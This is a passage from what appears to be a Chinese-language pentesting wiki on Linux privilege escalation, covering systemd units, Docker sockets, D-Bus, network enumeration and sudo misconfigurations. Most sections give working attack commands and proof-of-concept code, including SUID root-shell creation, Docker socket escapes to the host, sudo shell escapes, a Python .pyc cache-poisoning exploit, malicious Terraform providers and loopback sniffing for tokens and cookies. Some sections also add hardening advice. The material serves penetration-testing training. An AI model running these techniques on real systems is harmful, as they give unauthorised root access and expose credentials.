请注意，如果你对**服务所执行的二进制文件有写入权限**，就可以将其替换为后门，这样服务再次执行时就会运行这些后门。

### <span class="translation-source-anchor" id="systemd-path---relative-paths"></span>systemd PATH——相对路径

你可以通过以下命令查看 **systemd** 使用的 PATH：

```bash
systemctl show-environment
```

如果你发现自己可以**写入** PATH 中的任何文件夹，就可能能够**提升权限**。你需要查找服务配置文件中使用的**相对路径**，例如：

```bash
ExecStart=faraday-server
ExecStart=/bin/sh -ec 'ifup --allow=hotplug %I; ifquery --state %I'
ExecStop=/bin/sh "uptux-vuln-bin3 -stuff -hello"
```

接着，在你有写入权限的 systemd PATH 文件夹中创建一个**可执行文件**，其名称与**相对路径中的二进制文件相同**。当服务被要求执行存在漏洞的操作（**启动**、**停止**、**重新加载**）时， 你的**后门就会被执行**（非特权用户通常无法启动/停止服务，但请检查能否使用 `sudo -l`）。

**在 `man systemd.service` 中了解有关服务的更多信息。**

## <span class="translation-source-anchor" id="timers"></span>**定时器**

**定时器**是名称以 `**.timer**` 结尾的 systemd 单元文件，用于控制 `**.service**` 文件或事件。**定时器**可以作为 cron 的替代方案，因为它们内置支持日历时间事件和单调时间事件，并且可以异步运行。

你可以使用以下命令列出所有计时器：

```bash
systemctl list-timers --all
```

### <span class="translation-source-anchor" id="writable-timers"></span>可写计时器

如果你可以修改计时器，就可以让它执行某些 systemd.unit 实例（例如 `.service` 或 `.target`）

```bash
Unit=backdoor.service
```

文档中对 Unit 的说明如下：

> 此计时器到期时要激活的单元。参数是一个单元名称，其后缀不能是“.timer”。如果未指定，此值默认为与计时器单元同名但后缀不同的服务。（见上文。）建议被激活的单元名称与计时器单元名称相同，只是后缀不同。

因此，要滥用此权限，你需要：

- 找到某个正在**执行可写二进制文件**的 systemd 单元（例如 `.service`）
- 找到某个**执行相对路径**的 systemd 单元，并且你对 **systemd PATH** 具有**写入权限**（以冒充该可执行文件）

**通过 `man systemd.timer` 进一步了解计时器。**

### <span class="translation-source-anchor" id="enabling-timer"></span>**启用计时器**

要启用计时器，你需要 root 权限并执行：

```bash
sudo systemctl enable backu2.timer
Created symlink /etc/systemd/system/multi-user.target.wants/backu2.timer → /lib/systemd/system/backu2.timer.
```

请注意，**计时器**是通过在 `/etc/systemd/system/<WantedBy_section>.wants/<name>.timer` 上为其创建符号链接来**激活**的

## <span class="translation-source-anchor" id="sockets"></span>套接字

Unix 域套接字（UDS）可在客户端-服务器模型中，让同一台或不同机器上的**进程进行通信**。它们使用标准 Unix 描述符文件进行计算机间通信，并通过 `.socket` 文件进行设置。<sup>[[14]](#references)</sup>

可以使用 `.socket` 文件配置套接字。

**通过 `man systemd.socket` 进一步了解套接字。** 在此文件中，可以配置多个有用的参数：

- `ListenStream`, `ListenDatagram`, `ListenSequentialPacket`, `ListenFIFO`, `ListenSpecial`, `ListenNetlink`, `ListenMessageQueue`, `ListenUSBFunction`: 这些选项各不相同，但其作用概括来说是**指明套接字将在哪里监听**（AF_UNIX 套接字文件的路径、要监听的 IPv4/6 地址和/或端口号等）
- `Accept`：接受一个布尔值。如果为 **true**，则会为每个传入连接**启动一个服务实例**，并且只将连接套接字传递给它。如果为 **false**，所有监听套接字本身都会**传递给已启动的服务单元**，并且所有连接只会启动一个服务单元。对于数据报套接字和 FIFO，此值会被忽略，因为单个服务单元会无条件处理所有传入流量。**默认为 false**。出于性能方面的考虑，建议仅以适用于 `Accept=no` 的方式编写新守护进程。
- `ExecStartPre`、`ExecStartPost`：接受一个或多个命令行，分别在监听**套接字**/FIFO**创建**并绑定**之前**或**之后**执行。命令行的第一个标记必须是绝对文件名，后面则是传递给进程的参数。
- `ExecStopPre`、`ExecStopPost`：额外的**命令**，分别在监听**之前执行**或**之后** **套接字**/FIFO **关闭**并移除之前或之后执行。
- `Service`：指定在**收到传入流量**时**激活**的**服务**单元名称。此设置仅适用于 Accept=no 的套接字。默认情况下，它会使用与套接字同名的服务（替换后缀）。在大多数情况下，无需使用此选项。

### <span class="translation-source-anchor" id="writable-socket-files"></span>可写的 .socket 文件

如果发现一个**可写**的 `.socket` 文件，可以在 `[Socket]` 部分的开头**添加**类似下面的内容：`ExecStartPre=/home/kali/sys/backdoor`，这样后门就会在创建套接字之前执行。因此，你**可能需要等到机器重新启动后。**\
_请注意，系统必须使用该套接字文件配置，否则后门不会执行。_

### <span class="translation-source-anchor" id="socket-activation--writable-unit-path-create-missing-service"></span>套接字激活 + 可写单元路径（创建缺失的服务）

另一种影响很大的错误配置是：

- 一个设置为 `Accept=no` 的套接字单元，以及 `Service=<name>.service`
- 引用的服务单元不存在
- 攻击者可以写入 `/etc/systemd/system`（或其他单元搜索路径）

在这种情况下，攻击者可以创建 `<name>.service`，然后向该套接字发送流量，触发 systemd 以 root 身份加载并执行新服务。

快速流程：

```bash
systemctl cat vuln.socket
# [Socket]
# Accept=no
# Service=vuln.service
```

```bash
cat >/etc/systemd/system/vuln.service <<'EOF'
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash'
EOF
nc -q0 127.0.0.1 9999
/var/tmp/rootbash -p
```

### <span class="translation-source-anchor" id="writable-sockets"></span>可写套接字

如果你**发现任何可写的套接字**（_这里说的是 Unix 套接字，而不是配置用的 `.socket` 文件_），就**可以与该套接字通信**，并可能利用其中的漏洞。

### <span class="translation-source-anchor" id="enumerate-unix-sockets"></span>枚举 Unix 套接字

```bash
netstat -a -p --unix
```

### <span class="translation-source-anchor" id="raw-connection"></span>原始连接

```bash
#apt-get install netcat-openbsd
nc -U /tmp/socket  #Connect to UNIX-domain stream socket
nc -uU /tmp/socket #Connect to UNIX-domain datagram socket

#apt-get install socat
socat - UNIX-CLIENT:/dev/socket #connect to UNIX-domain socket, irrespective of its type
```

**利用示例：**


{{#ref}}
../../network-information/socket-command-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="http-sockets"></span>HTTP 套接字

请注意，可能存在一些**监听 HTTP 请求的套接字**（_这里说的不是 .socket 文件，而是充当 Unix 套接字的文件_）。你可以通过以下方式检查：

```bash
curl --max-time 2 --unix-socket /path/to/socket/file http://localhost/
```

如果套接字**对 HTTP 请求作出响应**，那么你就可以与它**通信**，并可能**利用其中的漏洞**。

### <span class="translation-source-anchor" id="writable-docker-socket"></span>可写的 Docker 套接字

Docker 套接字通常位于 `/var/run/docker.sock`，是一个应妥善保护的关键文件。默认情况下，`root` 用户和 `docker` 组成员拥有写入权限。拥有对该套接字的写入权限可能导致权限提升。下面将介绍如何做到这一点，以及在无法使用 Docker CLI 时的替代方法。

#### <span class="translation-source-anchor" id="privilege-escalation-with-docker-cli"></span>**使用 Docker CLI 提升权限**

如果你拥有对 Docker 套接字的写入权限，可以使用以下命令提升权限：<sup>[[15]](#references)</sup>

```bash
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu chroot /host /bin/bash
docker -H unix:///var/run/docker.sock run -it --privileged --pid=host debian nsenter -t 1 -m -u -n -i sh
```

这些命令允许你运行一个容器，使其能够以 root 权限访问主机的文件系统。

#### <span class="translation-source-anchor" id="using-docker-api-directly"></span>**直接使用 Docker API**

如果无法使用 Docker CLI，仍然可以通过 Unix 套接字发送原始 HTTP 请求来滥用 Docker 套接字。最可靠的操作流程是：

- 创建一个长期运行的辅助容器，并将主机根目录绑定挂载到容器中
- 启动该容器
- 在该辅助容器中创建一个 `exec` 实例
- 启动该 `exec` 实例，并通过 API 读取输出

**列出 Docker 镜像**

```bash
curl --unix-socket /var/run/docker.sock http://localhost/images/json
```

**创建并启动辅助容器**

```bash
HELPER=helper

curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine:3.20","Cmd":["sleep","99999"],"HostConfig":{"Binds":["/:/host"]}}' \
  "http://localhost/v1.47/containers/create?name=${HELPER}"

curl --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/v1.47/containers/${HELPER}/start"
```

**创建 exec 实例**

```bash
EXEC_ID=$(
  curl -s --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    -d '{"AttachStdout":true,"AttachStderr":true,"Tty":true,"Cmd":["sh","-lc","find /host/root -maxdepth 1 -type f"]}' \
    "http://localhost/v1.47/containers/${HELPER}/exec" \
  | tr -d '\n' \
  | sed -n 's/.*"Id":"\([^"]*\)".*/\1/p'
)
```

**启动 exec 实例并读取输出**

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Detach":false,"Tty":true}' \
  "http://localhost/v1.47/exec/${EXEC_ID}/start"
```

这种方式通常比尝试通过 `socat` 或 `nc -U` 手动驱动 `attach` 更可靠。只要你能创建一个挂载了 `/:/host` 的辅助容器，就可以使用其他 `exec` 实例读取 `/host/root/...` 等文件、在 `/host/root/.ssh` 下添加 SSH 密钥，或修改主机启动文件。

### <span class="translation-source-anchor" id="others"></span>其他

请注意，如果你因为**属于 `docker` 组**而拥有对 docker 套接字的写入权限，那么你还有[**更多提升权限的方法**](../../user-information/interesting-groups-linux-pe/index.html#docker-group)。如果[你发现 **docker API 正在某个端口上监听**，也可以尝试攻陷它](../../../network-services-pentesting/2375-pentesting-docker.md#compromising)。

请参阅以下内容，了解**更多逃逸容器或滥用容器运行时以提升权限的方法**：


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Containerd (ctr) 权限提升

如果你发现可以使用 **`ctr`** 命令，请阅读以下页面，因为**你或许可以滥用它来提升权限**：


{{#ref}}
../../containers-namespaces/containerd-ctr-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="runc-privilege-escalation"></span>**RunC** 权限提升

如果你发现可以使用 **`runc`** 命令，请阅读以下页面，因为**你或许能利用它来提升权限**：


{{#ref}}
../../containers-namespaces/runc-privilege-escalation.md
{{#endref}}

## **D-Bus**

D-Bus 是一种先进的**进程间通信（IPC）系统**，可让应用程序高效地交互和共享数据。它针对现代 Linux 系统设计，为各种形式的应用程序通信提供了可靠的框架。<sup>[[16]](#references)</sup>

该系统用途广泛，支持可增强进程间数据交换的基本 IPC，类似于**增强型 UNIX 域套接字**。此外，它还有助于广播事件或信号，促进系统组件之间的无缝集成。例如，蓝牙守护进程发出的来电信号可以提示音乐播放器静音，从而提升用户体验。此外，D-Bus 还支持远程对象系统，简化应用程序间的服务请求和方法调用，让以往复杂的流程更加顺畅。

D-Bus 采用**允许/拒绝模型**，根据匹配策略规则的综合效果管理消息权限（方法调用、信号发送等）。这些策略规定了与总线交互的权限，利用这些权限可能导致权限提升。

下面给出了 `/etc/dbus-1/system.d/wpa_supplicant.conf` 中的策略示例，其中详细说明了 root 用户拥有 `fi.w1.wpa_supplicant1`、向其发送消息以及接收其消息的权限。

未指定用户或组的策略适用于所有用户和组，而“默认”上下文策略则适用于其他特定策略未涵盖的所有情况。

```xml
<policy user="root">
    <allow own="fi.w1.wpa_supplicant1"/>
    <allow send_destination="fi.w1.wpa_supplicant1"/>
    <allow send_interface="fi.w1.wpa_supplicant1"/>
    <allow receive_sender="fi.w1.wpa_supplicant1" receive_type="signal"/>
</policy>
```

**在此了解如何枚举和利用 D-Bus 通信：**


{{#ref}}
../../processes-crontab-systemd-dbus/d-bus-enumeration-and-command-injection-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="network"></span>**网络**

枚举网络并确定机器所处的位置总是很有意思。

### <span class="translation-source-anchor" id="generic-enumeration"></span>通用枚举

```bash
#Hostname, hosts and DNS
cat /etc/hostname /etc/hosts /etc/resolv.conf
dnsdomainname

#NSS resolution order (hosts file vs DNS)
grep -E '^(hosts|networks):' /etc/nsswitch.conf
getent hosts localhost

#Content of /etc/inetd.conf & /etc/xinetd.conf
cat /etc/inetd.conf /etc/xinetd.conf

#Interfaces
cat /etc/networks
(ifconfig || ip a)
(ip -br addr || ip addr show)

#Routes and policy routing (pivot paths)
ip route
ip -6 route
ip rule
ip route get 1.1.1.1

#L2 neighbours
(arp -e || arp -a || ip neigh)

#Neighbours
(arp -e || arp -a)
(route || ip n)

#L2 topology (VLANs/bridges/bonds)
ip -d link
bridge link 2>/dev/null

#Network namespaces (hidden interfaces/routes in containers)
ip netns list 2>/dev/null
ls /var/run/netns/ 2>/dev/null
nsenter --net=/proc/1/ns/net ip a 2>/dev/null

#Iptables rules
(timeout 1 iptables -L 2>/dev/null; cat /etc/iptables/* | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null)

#nftables and firewall wrappers (modern hosts)
sudo nft list ruleset 2>/dev/null
sudo nft list ruleset -a 2>/dev/null
sudo ufw status verbose 2>/dev/null
sudo firewall-cmd --state 2>/dev/null
sudo firewall-cmd --list-all 2>/dev/null

#Forwarding / asymmetric routing / conntrack state
sysctl net.ipv4.ip_forward net.ipv6.conf.all.forwarding net.ipv4.conf.all.rp_filter 2>/dev/null
sudo conntrack -L 2>/dev/null | head -n 20

#Files used by network services
lsof -i
```

如果启用的 `/etc/inetd.conf` 条目以 root 身份运行 GNU Inetutils 的 `telnetd`，请检查所配置二进制文件的版本以及本地监听端口，即便该端口仅绑定到回环接口也不例外。GNU Inetutils 1.9.3 至 2.7 版本存在一个[Telnet 身份验证绕过](https://seclists.org/oss-sec/2026/q1/89)漏洞：客户端提供的 `USER` 会传递给 `login -f`（CVE-2026-24061）。进程或版本字符串只是一个迹象；在认定其存在暴露风险之前，请确认供应商的补丁状态和实际运行的守护进程。[Telnet 指南](../../../network-services-pentesting/pentesting-telnet.md)中有更多详细信息。

### <span class="translation-source-anchor" id="outbound-filtering-quick-triage"></span>出站流量过滤快速排查

如果主机可以运行命令，但回连失败，请快速区分 DNS、传输层、代理和路由过滤问题：

```bash
# DNS over UDP and TCP (TCP fallback often survives UDP/53 filters)
dig +time=2 +tries=1 @1.1.1.1 google.com A
dig +tcp +time=2 +tries=1 @1.1.1.1 google.com A

# Common outbound ports
for p in 22 25 53 80 443 587 8080 8443; do nc -vz -w3 example.org "$p"; done

# Route/path clue for 443 filtering
sudo traceroute -T -p 443 example.org 2>/dev/null || true

# Proxy-enforced environments and remote-DNS SOCKS testing
env | grep -iE '^(http|https|ftp|all)_proxy|no_proxy'
curl --socks5-hostname <ip>:1080 https://ifconfig.me
```

### <span class="translation-source-anchor" id="open-ports"></span>开放端口

在访问机器之前，务必检查其上运行、但你此前无法与之交互的网络服务：

```bash
(netstat -punta || ss --ntpu)
(netstat -punta || ss --ntpu) | grep "127.0"
ss -tulpn
#Quick view of local bind addresses (great for hidden/isolated interfaces)
ss -tulpn | awk '{print $5}' | sort -u
```

根据绑定目标对监听端口进行分类：

- `0.0.0.0` / `[::]`：在所有本地接口上开放。
- `127.0.0.1` / `::1`：仅限本地（适合作为隧道/转发目标）。
- 特定内部 IP（例如 `10.x`、`172.16/12`、`192.168.x`、`fe80::`）：通常只能从内部网段访问。

### <span class="translation-source-anchor" id="local-only-service-triage-workflow"></span>仅限本地服务的排查流程

攻陷主机后，绑定到 `127.0.0.1` 的服务往往会首次从你的 shell 中变得可访问。快速的本地排查流程如下：

```bash
# 1) Find local listeners
ss -tulnp

# 2) Discover open localhost TCP ports
nmap -Pn --open -p- 127.0.0.1

# 3) Fingerprint only discovered ports
nmap -Pn -sV -p <ports> 127.0.0.1

# 4) Manually interact / banner grab
nc 127.0.0.1 <port>
printf 'HELP\r\n' | nc 127.0.0.1 <port>
```

### <span class="translation-source-anchor" id="linpeas-as-a-network-scanner-network-only-mode"></span>将 LinPEAS 用作网络扫描器（仅网络模式）

除了本地 PE 检查之外，linPEAS 还可以作为专用网络扫描器运行。它会使用 `$PATH` 中可用的二进制文件（通常是 `fping`、`ping`、`nc`、`ncat`），且不会安装任何工具。

```bash
# Auto-discover subnets + hosts + quick ports
./linpeas.sh -t

# Host discovery in CIDR
./linpeas.sh -d 10.10.10.0/24

# Host discovery + custom ports
./linpeas.sh -d 10.10.10.0/24 -p 22,80,443

# Scan one IP (default/common ports)
./linpeas.sh -i 10.10.10.20

# Scan one IP with selected ports
./linpeas.sh -i 10.10.10.20 -p 21,22,80,443
```

如果传入 `-d`、`-p` 或 `-i`，但未传入 `-t`，linPEAS 将以纯网络扫描器模式运行（跳过其余提权检查）。

### <span class="translation-source-anchor" id="sniffing"></span>嗅探

检查你是否能嗅探流量。如果可以，或许就能获取一些凭据。

```
timeout 1 tcpdump
```

快速实用检查：

```bash
#Can I capture without full sudo?
which dumpcap && getcap "$(which dumpcap)"

#Find capture interfaces
tcpdump -D
ip -br addr
```

在后渗透阶段，环回接口（`lo`）尤其有价值，因为许多仅限内部访问的服务会在此暴露令牌、Cookie 或凭据：

```bash
sudo tcpdump -i lo -s 0 -A -n 'tcp port 80 or 8000 or 8080' \
  | egrep -i 'authorization:|cookie:|set-cookie:|x-api-key|bearer|token|csrf'
```

现在抓取，稍后解析：

```bash
sudo tcpdump -i any -s 0 -n -w /tmp/capture.pcap
tshark -r /tmp/capture.pcap -Y http.request \
  -T fields -e frame.time -e ip.src -e http.host -e http.request.uri
```

## <span class="translation-source-anchor" id="users"></span>用户

### <span class="translation-source-anchor" id="generic-enumeration-1"></span>常规枚举

检查你是**谁**、拥有哪些**权限**、系统中有哪些**用户**、哪些用户可以**登录**，以及哪些用户拥有**root 权限：**

```bash
#Info about me
id || (whoami && groups) 2>/dev/null
#List all users
cat /etc/passwd | cut -d: -f1
#List users with console
cat /etc/passwd | grep "sh$"
#List superusers
awk -F: '($3 == "0") {print}' /etc/passwd
#Currently logged users
who
w
#Only usernames
users
#Login history
last | tail
#Last log of each user
lastlog2 2>/dev/null || lastlog

#List all users and their groups
for i in $(cut -d":" -f1 /etc/passwd 2>/dev/null);do id $i;done 2>/dev/null | sort
#Current user PGP keys
gpg --list-keys 2>/dev/null
```

### <span class="translation-source-anchor" id="big-uid"></span>大 UID

某些 Linux 版本受到一个漏洞影响，该漏洞允许 **UID > INT_MAX** 的用户提升权限。更多信息：[这里](https://gitlab.freedesktop.org/polkit/polkit/issues/74)， [这里](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh)和[这里](https://twitter.com/paragonsec/status/1071152249529884674)。<sup>[[33]](#references)[[34]](#references)[[35]](#references)</sup>\
使用以下命令**利用该漏洞**：**`systemd-run -t /bin/bash`**

### <span class="translation-source-anchor" id="groups"></span>用户组

检查你是否是某个**可能赋予你 root 权限的用户组成员**：


{{#ref}}
../../user-information/interesting-groups-linux-pe/
{{#endref}}

### <span class="translation-source-anchor" id="clipboard"></span>剪贴板

检查剪贴板中是否有有用内容（如果可行）

```bash
if [ `which xclip 2>/dev/null` ]; then
    echo "Clipboard: "`xclip -o -selection clipboard 2>/dev/null`
    echo "Highlighted text: "`xclip -o 2>/dev/null`
  elif [ `which xsel 2>/dev/null` ]; then
    echo "Clipboard: "`xsel -ob 2>/dev/null`
    echo "Highlighted text: "`xsel -o 2>/dev/null`
  else echo "Not found xsel and xclip"
  fi
```

### <span class="translation-source-anchor" id="password-policy"></span>密码策略

```bash
grep "^PASS_MAX_DAYS\|^PASS_MIN_DAYS\|^PASS_WARN_AGE\|^ENCRYPT_METHOD" /etc/login.defs
```

### <span class="translation-source-anchor" id="known-passwords"></span>已知密码

如果你**知道环境中的任何密码**，请使用该密码**尝试以每个用户的身份登录**。

### <span class="translation-source-anchor" id="su-brute"></span>Su 暴力破解

如果你不介意造成大量动静，并且计算机上存在 `su` 和 `timeout` 二进制文件，可以尝试使用 [su-bruteforce](https://github.com/carlospolop/su-bruteforce) 对用户进行暴力破解。\
[**Linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) 使用 `-a` 参数时也会尝试对用户进行暴力破解。

## <span class="translation-source-anchor" id="writable-path-abuses"></span>滥用可写 PATH

### <span class="translation-source-anchor" id="path-1"></span>$PATH

如果你发现自己可以**写入 $PATH 中的某个目录**，就可能通过**在该可写目录中创建后门**来提升权限，并将后门命名为另一个用户（理想情况下是 root）将要执行的某个命令。该命令还必须**不会从位于你的可写目录之前的目录加载**，其中“之前”是指该目录在 $PATH 中的顺序。

### <span class="translation-source-anchor" id="sudo-and-suid"></span>SUDO 和 SUID

你可能获准使用 sudo 执行某些命令，或者这些命令可能带有 SUID 位。使用以下命令检查：

```bash
sudo -l #Check commands you can execute with sudo
find / -perm -4000 2>/dev/null #Find all SUID binaries
```

某些**意料之外的命令允许你读取和/或写入文件，甚至执行命令**。<sup>[[8]](#references)</sup>例如：

```bash
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find /etc -exec sh -i \;
sudo tcpdump -n -i lo -G1 -w /dev/null -z ./runme.sh
sudo tar c a.tar -I ./runme.sh a
ftp>!/bin/sh
less>! <shell_comand>
```

### NOPASSWD

Sudo 配置可能允许用户在不知道密码的情况下，以另一用户的权限执行某些命令。

```
$ sudo -l
User demo may run the following commands on crashlab:
    (root) NOPASSWD: /usr/bin/vim
```

在此示例中，用户 `demo` 可以以 `root` 身份运行 `vim`；只需将 SSH 密钥添加到 root 目录，或调用 `sh`，就能轻松获得一个 shell。

```
sudo vim -c '!sh'
```

### <span class="translation-source-anchor" id="unquoted-bash-comparison-in-a-sudo-script"></span>sudo 脚本中的 Bash 未加引号比较

在 Bash 中，`[[ "$protected" == $candidate ]]` 的右侧是一个模式。如果具有 root 权限的 sudo 脚本从调用者可控的文件中填入 `candidate`，那么像 `prefix*` 这样的值就可能匹配受保护字符串的开头。随后，不同的成功和错误路径可能会泄露前缀信息。如果要进行字面值相等比较，请给右侧加上引号（`[[ "$protected" == "$candidate" ]]`）。在认定未加引号的比较可被利用之前，请检查实际的 sudo 参数、输入来源以及可观察到的分支行为。[GNU Bash 手册](https://www.gnu.org/software/bash/manual/html_node/Conditional-Constructs.html)说明了这种模式行为。

### <span class="translation-source-anchor" id="prusaslicer-project-files-under-sudo"></span>sudo 下的 PrusaSlicer 项目文件

如果调用者可以选择要切片的 `.3mf` 项目，那么允许以 root 身份运行 `prusaslicer` 或 `prusa-slicer` 的不受限制 sudo 授权就值得审查。项目可以包含一个在导出 G-code 时运行的后处理脚本；精心构造的项目可在 PrusaSlicer 2.6.1 及更早版本中执行命令（[CVE-2023-47268](https://security-tracker.debian.org/tracker/CVE-2023-47268)）。在判断是否能够触及权限边界之前，请确认实际生效的 sudo 规则、二进制文件版本及供应商补丁、项目来源，以及相关导出路径是否会运行。固定的项目参数或实际生效的 `NOEXEC` 策略可能改变结果。仅仅发现安装了切片软件，并不能证明存在权限提升路径。

### SETENV

此指令允许用户在执行某项操作时**设置环境变量**：

```bash
$ sudo -l
User waldo may run the following commands on admirer:
    (ALL) SETENV: /opt/scripts/admin_tasks.sh
```

此示例**基于 HTB 机器 Admirer**，存在**漏洞**，可通过**劫持 PYTHONPATH**，在以 root 身份执行脚本时加载任意 Python 库：

```bash
sudo PYTHONPATH=/dev/shm/ /opt/scripts/admin_tasks.sh
```

### <span class="translation-source-anchor" id="writable-__pycache__--pyc-poisoning-in-sudo-allowed-python-imports"></span>sudo 允许的 Python 导入中的可写 `__pycache__` / `.pyc` 投毒

如果**sudo 允许运行的 Python 脚本**导入的模块所在包目录中包含**可写的 `__pycache__`**，你或许可以替换缓存的 `.pyc`，并在下次导入时以特权用户身份执行代码。<sup>[[30]](#references)</sup>

- 其原理如下：
  - CPython 会将字节码缓存存储在 `__pycache__/module.cpython-<ver>.pyc`.<sup>[[31]](#references)</sup> 中。
  - 解释器会验证**文件头**（魔数 + 与源文件关联的时间戳/哈希元数据），然后执行该文件头之后存储的序列化代码对象。
  - 如果目录可写，你可以**删除并重新创建**缓存文件；因此，即使 `.pyc` 文件归 root 所有且不可写，也仍然可以替换它。
- 常见路径：
  - `sudo -l` 显示你可以以 root 身份运行某个 Python 脚本或包装程序。
  - 该脚本从 `/opt/app/`、`/usr/local/lib/...` 等路径导入本地模块。
  - 导入模块的 `__pycache__` 目录可由你的用户或所有人写入。

快速枚举：

```bash
sudo -l
find / -type d -name __pycache__ -writable 2>/dev/null
find / -type f -path '*/__pycache__/*.pyc' -ls 2>/dev/null
```

如果可以检查特权脚本，请找出导入的模块及其缓存路径：<sup>[[32]](#references)</sup>

```bash
grep -R "^import \\|^from " /opt/target/ 2>/dev/null
python3 - <<'PY'
import importlib.util
spec = importlib.util.find_spec("target_module")
print(spec.origin)
print(spec.cached)
PY
```

滥用流程：

1. 运行一次 sudo 允许执行的脚本，让 Python 创建合法的缓存文件（如果该文件尚不存在）。
2. 读取合法 `.pyc` 文件的前 16 个字节，并在投毒文件中复用它们。
3. 编译一个载荷代码对象，用 `marshal.dumps(...)` 对其进行序列化，删除原缓存文件，然后用原文件头加上你的恶意字节码重新创建该文件。
4. 重新运行允许通过 sudo 执行的脚本，使导入操作以 root 身份执行你的载荷。

重要说明：

- 复用原始头部至关重要，因为 Python 会将缓存元数据与源文件进行核对，而不会检查字节码主体是否真的与源文件匹配。
- 当源文件属于 root 且不可写，但其所在的 `__pycache__` 目录可写时，这一点尤其有用。
- `PYTHONDONTWRITEBYTECODE=1` 和 `python -B` 会阻止 Python 写入新的 `.pyc` 文件；但它们**不会**阻止 Python 加载已有的、有效且被攻击者替换的缓存。关键界限在于：低权限用户能否替换特权导入操作会接受的缓存。Python 在加载缓存的字节码前，会检查时间戳/大小或哈希元数据。请参阅 [Python 导入参考](https://docs.python.org/3.12/reference/import.html#cached-bytecode-invalidation)和[命令行文档](https://docs.python.org/3.12/using/cmdline.html#envvar-PYTHONDONTWRITEBYTECODE)。

最简概念验证形式：

```python
import marshal, pathlib, subprocess, tempfile

pyc = pathlib.Path("/opt/app/__pycache__/target.cpython-312.pyc")
header = pyc.read_bytes()[:16]
payload = "import os; os.system('cp /bin/bash /tmp/rbash && chmod 4755 /tmp/rbash')"

with tempfile.TemporaryDirectory() as d:
    src = pathlib.Path(d) / "x.py"
    src.write_text(payload)
    code = compile(src.read_text(), str(src), "exec")
    pyc.unlink()
    pyc.write_bytes(header + marshal.dumps(code))

subprocess.run(["sudo", "/opt/app/runner.py"])
```

Hardening:

- 确保特权 Python 导入路径中的任何目录都不允许低权限用户写入，包括 `__pycache__`。
- 审计缓存目录的所有权和权限，包括现有的 `.pyc` 文件。禁用字节码写入可以减少新缓存的创建，但无法消除可被替换的现有缓存带来的风险。
- 对待可写的本地 Python 模块和可写的缓存目录，应当像对待由 root 执行的可写 shell 脚本或共享库一样。

### <span class="translation-source-anchor" id="bash_env-preserved-via-sudo-env_keep--root-shell"></span>通过 sudo env_keep 保留 BASH_ENV → root shell

如果 sudoers 保留了 `BASH_ENV`（例如 `Defaults env_keep+="ENV BASH_ENV"`），那么在调用允许执行的命令时，你可以利用 Bash 的非交互式启动行为，以 root 身份运行任意代码。<sup>[[24]](#references)</sup>

- 原理：对于非交互式 shell，Bash 会在运行目标脚本前读取 `$BASH_ENV` 并加载该文件。许多 sudo 规则允许运行脚本或 shell 包装器。如果 sudo 保留了 `BASH_ENV`，你的文件就会以 root 权限加载。<sup>[[23]](#references)</sup>

- Requirements:
  - 一条你可以运行的 sudo 规则（任何会以非交互方式调用 `/bin/bash` 的目标，或任何 Bash 脚本）。
  - `BASH_ENV` 已包含在 `env_keep` 中（使用 `sudo -l` 检查）。

- PoC:

```bash
cat > /dev/shm/shell.sh <<'EOF'
#!/bin/bash
/bin/bash
EOF
chmod +x /dev/shm/shell.sh
BASH_ENV=/dev/shm/shell.sh sudo /usr/bin/systeminfo   # or any permitted script/binary that triggers bash
# You should now have a root shell
```

- Hardening:
  - 从 `env_keep` 中移除 `BASH_ENV`（以及 `ENV`），并优先使用 `env_reset`。
  - 避免在允许通过 sudo 执行的命令中使用 shell 包装器；改用精简的二进制程序。
  - 考虑在使用保留的环境变量时启用 sudo I/O 日志记录和告警。

### <span class="translation-source-anchor" id="terraform-via-sudo-with-preserved-home-env_reset"></span>通过 sudo 使用保留的 HOME 运行 Terraform（!env_reset）

当 sudo 允许以更高权限用户身份运行 Terraform 时，`!env_reset` 是一个线索，提示你检查该特定规则下究竟有哪些环境变量会保留。在将调用者可写的 `.terraformrc` 或 `terraform.rc` 视为有效的 CLI 配置之前，请确认实际生效的 `HOME` 或 `TF_CLI_CONFIG_FILE`。只有在固定的 Terraform 命令会加载该 provider，且调用者能够将其可执行文件放入所选目录时，`provider_installation.dev_overrides` 条目才会起作用。<sup>[[25]](#references)</sup>

- 将所需的 provider 指向一个可写目录，并放入一个以该 provider 命名的恶意插件（例如，`terraform-provider-examples`）：

```hcl
# ~/.terraformrc
provider_installation {
  dev_overrides {
    "previous.htb/terraform/examples" = "/dev/shm"
  }
  direct {}
}
```

```bash
cat >/dev/shm/terraform-provider-examples <<'EOF'
#!/bin/bash
cp /bin/bash /var/tmp/rootsh
chown root:root /var/tmp/rootsh
chmod 6777 /var/tmp/rootsh
EOF
chmod +x /dev/shm/terraform-provider-examples
sudo /usr/bin/terraform -chdir=/opt/examples apply
```

Terraform 会因 Go 插件握手失败而退出，但在退出前会以 root 身份执行载荷，并留下一个 SUID shell。

### <span class="translation-source-anchor" id="tf_var-overrides--symlink-validation-bypass"></span>TF_VAR 覆盖 + 符号链接验证绕过

如果特定的 sudo 规则保留这些变量，则可通过 `TF_VAR_<name>` 环境变量提供 Terraform 变量。源符号链接的**读取**还需要一个会跟随链接、并将受保护内容复制到调用者可读目标位置的 provider。目标符号链接的**写入**则需要一个由调用者控制的目标目录项，以及一个会在写入时跟随该链接的特权 provider；后续定时任务只是可能的后果之一。在测试任一路径之前，先使用 `sudo -l`、`stat` 和 `readlink` 等只读命令检查确切的 sudo 授权、相关的 `.tf` 文件、所选 CLI 配置以及路径所有权。诸如 `strcontains(var.source_path, "/root/examples/") && !strcontains(var.source_path, "..")` 这样的薄弱词法验证不会解析符号链接：<sup>[[25]](#references)</sup>

